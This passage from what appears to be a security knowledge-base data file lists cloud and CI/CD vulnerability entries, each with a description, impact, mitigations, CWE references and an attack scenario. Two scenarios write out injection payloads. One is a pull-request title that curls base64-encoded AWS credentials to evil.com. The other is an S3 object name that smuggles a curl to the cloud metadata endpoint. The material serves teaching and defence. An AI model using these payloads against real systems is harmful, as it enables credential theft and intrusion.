        ),
        "mitigations": [
            "Never interpolate ${{ github.event.* }} directly into shell run steps; use environment variables instead",
            "Use intermediate environment variable assignment: env: VAR: ${{ input }} then $VAR in shell",
            "Restrict workflow permissions to minimum required (permissions: contents: read)",
            "Require pull request approval before running CI on external contributor PRs",
            "Use OIDC for cloud credentials in CI instead of long-lived secrets",
        ],
        "cwe_ids": ["CWE-78", "CWE-94"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A GitHub Actions workflow runs: `run: echo ${{ github.event.pull_request.title }}`. An "
            "attacker opens a PR with title `x'; curl https://evil.com/$(cat $HOME/.aws/credentials | base64)'` "
            "exfiltrating AWS credentials stored as GitHub Actions secrets."
        ),
        "references": [
            "https://securitylab.github.com/research/github-actions-untrusted-input/",
        ],
        "tags": ["ci-cd", "pipeline", "injection", "supply-chain", "github-actions"],
    },
    {
        "slug": "aws-cross-account-confusion",
        "title": "AWS Cross-Account Resource Confusion",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "Cloud"],
        "description": (
            "AWS cross-account resource confusion arises when IAM trust policies use the Principal element "
            "without an external condition, allowing any principal in a trusted account to assume the "
            "role — not just intended services. The 'confused deputy' problem also affects resource-based "
            "policies on S3, Lambda, SQS, and SNS where the AWS service principal is trusted without "
            "aws:SourceAccount or aws:SourceArn conditions."
        ),
        "impact": (
            "An attacker who controls any IAM principal in a trusted account can assume the cross-account "
            "role and gain access to resources in the target account. The confused deputy variant allows "
            "an attacker to abuse AWS service principals to access resources they should not be able to reach, "
            "potentially bypassing organizational controls and data boundaries."
        ),
        "mitigations": [
            "Use specific Principal ARNs in trust policies rather than entire account roots (arn:aws:iam::ACCOUNT:root)",
            "Add aws:SourceAccount and aws:SourceArn conditions to all resource policies trusting AWS service principals",
            "Use external IDs for cross-account role assumptions with third-party vendors",
            "Enable AWS Organizations SCPs to restrict which accounts can be trusted",
            "Regularly audit cross-account roles using IAM Access Analyzer cross-account findings",
        ],
        "cwe_ids": ["CWE-441", "CWE-284"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A company configures a Lambda execution role to be assumable by Principal: arn:aws:iam::PARTNER_ACCOUNT:root "
            "without an ExternalId. The partner company is later acquired, and a new engineer at the "
            "acquiring company assumes the role and accesses production customer data."
        ),
        "references": [
            "https://docs.aws.amazon.com/IAM/latest/UserGuide/confused-deputy.html",
        ],
        "tags": ["aws", "iam", "cross-account", "confused-deputy", "cloud"],
    },
    {
        "slug": "kubernetes-node-compromise",
        "title": "Kubernetes Worker Node Compromise",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "Critical",
        "platform_tags": ["Kubernetes", "Cloud"],
        "description": (
            "Worker nodes in a Kubernetes cluster run the kubelet daemon, which has access to all pod "
            "specs and secrets scheduled on that node. If an attacker achieves code execution on a "
            "worker node — through container escape, kubelet API exploitation, or direct node access — "
            "they can extract all secrets mounted in running pods, read the kubelet's service account "
            "token, and potentially escalate to control-plane access via the Kubernetes API."
        ),
        "impact": (
            "Node compromise exposes all secrets and credentials used by pods scheduled on that node. "
            "With the node's kubelet credential (system:node identity), an attacker may be able to "
            "register malicious nodes, intercept pod traffic, or exploit CVEs in the kubelet to gain "
            "broader cluster control. In cloud environments, the node's IAM instance role adds cloud "
            "account access to the blast radius."
        ),
        "mitigations": [
            "Enable Node Authorization and NodeRestriction admission controller to limit kubelet API access",
            "Distribute sensitive workloads across dedicated node pools with strict taints and tolerations",
            "Use node auto-repair and auto-upgrade to minimize time-to-patch for node vulnerabilities",
            "Restrict SSH access to nodes; use cloud-provider SSM/IAP instead of open port 22",
            "Implement Falco or similar runtime security to detect anomalous activity on nodes",
        ],
        "cwe_ids": ["CWE-284", "CWE-269"],
        "owasp_refs": [],
        "cve_ids": ["CVE-2021-25741"],
        "scenario": (
            "An attacker escapes a container via a privileged pod, gains root on the node, reads all "
            "secret volumes mounted at /var/lib/kubelet/pods/, extracts database credentials and "
            "OAuth tokens, and uses the node's IAM role to access production S3 buckets."
        ),
        "references": [
            "https://kubernetes.io/docs/reference/access-authn-authz/node/",
        ],
        "tags": ["kubernetes", "node", "cloud", "privilege-escalation", "kubelet"],
    },
    {
        "slug": "serverless-event-injection",
        "title": "Serverless Event Injection",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "Serverless functions process events from various sources including S3, SQS, SNS, DynamoDB "
            "Streams, and API Gateway. If a Lambda function processes event data and passes it to "
            "shell commands, SQL queries, or LDAP queries without sanitization, an attacker who can "
            "control the event source can inject malicious payloads. S3 object names, SQS message "
            "bodies, and SNS subjects are all attacker-controllable in certain architectures."
        ),
        "impact": (
            "Successful injection in serverless functions can lead to data exfiltration from connected "
            "datastores, unauthorized access to internal APIs, SSRF to cloud metadata services, or "
            "denial-of-service through recursive function invocations. The ephemeral nature of "
            "serverless execution makes forensic investigation challenging."
        ),
        "mitigations": [
            "Validate and sanitize all event input fields before processing, regardless of source",
            "Use parameterized queries for database operations triggered by serverless events",
            "Apply the principle of least privilege to Lambda execution roles",
            "Enable Lambda function URL throttling and dead-letter queues for error isolation",
            "Log all event inputs to CloudWatch and alert on anomalous patterns",
        ],
        "cwe_ids": ["CWE-78", "CWE-89", "CWE-20"],
        "owasp_refs": ["API10:2023"],
        "cve_ids": [],
        "scenario": (
            "A Lambda function triggered by S3 object creation passes the object key to a shell command: "
            "`os.system(f'process-file {event[key]}'). An attacker uploads a file named "
            "`x; curl http://169.254.169.254/latest/meta-data/ > /tmp/meta` exfiltrating IMDS data."
        ),
        "references": [
            "https://owasp.org/www-project-serverless-top-10/",
        ],
        "tags": ["serverless", "lambda", "injection", "cloud", "event-driven"],
    },
    {
        "slug": "cloud-function-dependency-confusion",
        "title": "Dependency Confusion in Cloud Build Pipelines",
        "category_slug": "cloud",
        "parent_slug": None,
        "severity": "High",
        "platform_tags": ["AWS", "GCP", "Azure", "Cloud"],
        "description": (
            "Dependency confusion attacks exploit package manager resolution logic that prefers public "
            "registries over private ones when a package name exists in both. If an organization uses "
            "internal packages hosted in Artifactory, CodeArtifact, or Nexus, an attacker who publishes "
            "a higher-versioned package with the same name to npm, PyPI, or RubyGems can cause builds "
            "to pull their malicious package instead of the internal one."
        ),
        "impact": (
            "A successful dependency confusion attack executes malicious code in CI/CD pipelines, "
            "developer workstations, and production container builds. The malicious package has access "
            "to environment variables (containing secrets), can exfiltrate source code, and can inject "
            "backdoors into build artifacts shipped to customers. Alex Birsan's 2021 research demonstrated "
            "this against Apple, Microsoft, and PayPal."
        ),
        "mitigations": [
            "Configure package managers to use only internal registries for internal package namespaces",
            "Register internal package names on public registries as squatting defense (empty packages)",
            "Use dependency pinning (exact version locks) and verify package hashes in lockfiles",
            "Implement software composition analysis (SCA) in CI to detect unexpected package sources",
            "Use npm's --prefer-offline or pip's --no-index flags during builds that should only use internal packages",
        ],
        "cwe_ids": ["CWE-494", "CWE-829"],
        "owasp_refs": [],
        "cve_ids": [],
        "scenario": (
            "A company uses an internal npm package named 'corp-auth-lib' hosted in their Artifactory. "
            "An attacker publishes 'corp-auth-lib@99.0.0' to public npm. The CI pipeline resolves "
            "the higher version from public npm, executes the malicious install script, and exfiltrates "
            "AWS credentials from the build environment."
        ),
        "references": [
            "https://medium.com/@alex.birsan/dependency-confusion-4a5d60fec610",
        ],
        "tags": ["supply-chain", "dependency-confusion", "cloud", "ci-cd", "package-manager"],
    },
]
